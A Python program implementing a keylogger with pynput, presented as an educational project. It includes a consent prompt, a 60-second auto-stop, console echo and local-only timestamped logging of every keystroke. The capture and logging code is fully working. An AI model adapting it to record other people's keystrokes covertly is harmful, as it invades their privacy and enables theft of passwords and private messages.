from pynput import keyboard
import datetime
import os

class SimpleKeylogger:
    def __init__(self, log_file="keylog.txt"):
        self.log_file = log_file
        self.current_keys = []
        
    def on_press(self, key):
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        try:
            if hasattr(key, 'char') and key.char is not None:
                key_data = f"[{timestamp}] Char: {key.char}"
                self.current_keys.append(key.char)
                print(f"Pressed: {key.char}")
            else:
                special_key = str(key).replace('Key.', '')
                key_data = f"[{timestamp}] Special: {special_key}"
                self.current_keys.append(f"<{special_key}>")
                print(f"Special key: {special_key}")
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(key_data + '\n')
                
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def on_release(self, key):
        if key == keyboard.Key.esc:
            print("\n🛑 Stopping keylogger...")
            return False
    
    def start(self):
        print("=" * 60)
        print("🔐 SIMPLE KEYLOGGER - EDUCATIONAL PURPOSE ONLY")
        print("=" * 60)
        print("\n⚠️  DISCLAIMER:")
        print("This tool is for EDUCATIONAL USE ONLY")
        print("Only use on systems you OWN or have EXPLICIT PERMISSION")
        print("Unauthorized use is ILLEGAL and UNETHICAL")
        print("=" * 60)
        
        confirm = input("\nDo you have permission to run this on this device? (yes/no): ")
        if confirm.lower() != 'yes':
            print("Exiting...")
            return
        
        print("\n✅ Keylogger started. Press ESC to stop.")
        print("-" * 40)
        
        with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()
        
        self.show_summary()
    
    def show_summary(self):
        if os.path.exists(self.log_file):
            with open(self.log_file, 'r', encoding='utf-8') as f:
                lines = f.readlines()
            
            print("\n" + "=" * 60)
            print("📊 SESSION SUMMARY")
            print("=" * 60)
            print(f"Total keystrokes logged: {len(lines)}")
            print(f"Log file: {self.log_file}")
            print(f"Last 5 entries:")
            
            for line in lines[-5:]:
                print(f"  {line.strip()}")

class EducationalKeylogger(SimpleKeylogger):
    def __init__(self, username="Student", log_file="keylog.txt"):
        super().__init__(log_file)
        self.username = username
        self.consent_given = False
        self.max_duration = 60
    
    def get_consent(self):
        print("\n" + "=" * 60)
        print("⚠️  CONSENT FORM")
        print("=" * 60)
        print(f"User: {self.username}")
        print(f"Purpose: Educational demonstration of keylogging")
        print(f"Duration: {self.max_duration} seconds (max)")
        print("\nThis program will:")
        print("1. Record all keystrokes typed")
        print("2. Save logs to a local file")
        print("3. NOT transmit any data")
        print("4. Stop automatically after duration")
        
        response = input("\nDo you consent to this logging? (yes/no): ").lower()
        self.consent_given = response == 'yes'
        
        if not self.consent_given:
            print("❌ Consent denied. Exiting...")
        return self.consent_given
    
    def start_with_consent(self):
        if not self.get_consent():
            return
        
        import threading
        timer = threading.Timer(self.max_duration, self.auto_stop)
        timer.start()
        
        print(f"\n✅ Logging started. Will auto-stop in {self.max_duration} seconds.")
        super().start()
    
    def auto_stop(self):
        print(f"\n⏰ Maximum duration ({self.max_duration}s) reached.")
        print("Stopping keylogger...")
        os._exit(0)

def main():
    print("=" * 60)
    print("🔐 KEYLOGGER PROJECT - EDUCATIONAL PURPOSE")
    print("=" * 60)
    
    while True:
        print("\nOptions:")
        print("1. Start Basic Keylogger")
        print("2. Start Educational Keylogger (with consent & auto-stop)")
        print("3. View Log File")
        print("4. Clear Log File")
        print("5. Exit")
        
        choice = input("\nEnter your choice (1-5): ").strip()
        
        if choice == '1':
            logger = SimpleKeylogger()
            logger.start()
            
        elif choice == '2':
            name = input("Enter your name: ") or "Student"
            logger = EducationalKeylogger(username=name)
            logger.start_with_consent()
            
        elif choice == '3':
            filename = input("Enter log filename (default: keylog.txt): ") or "keylog.txt"
            if os.path.exists(filename):
                with open(filename, 'r', encoding='utf-8') as f:
                    print("\n" + "=" * 60)
                    print("📄 LOG FILE CONTENTS")
                    print("=" * 60)
                    print(f.read())
            else:
                print("❌ Log file not found!")
                
        elif choice == '4':
            filename = input("Enter log filename (default: keylog.txt): ") or "keylog.txt"
            if os.path.exists(filename):
                confirm = input("Are you sure you want to clear the log? (yes/no): ")
                if confirm.lower() == 'yes':
                    open(filename, 'w').close()
                    print("✅ Log cleared!")
            else:
                print("❌ Log file not found!")
                
        elif choice == '5':
            print("\n👋 Goodbye! Remember: Use technology responsibly!")
            break
            
        else:
            print("❌ Invalid choice!")

if __name__ == "__main__":
    main()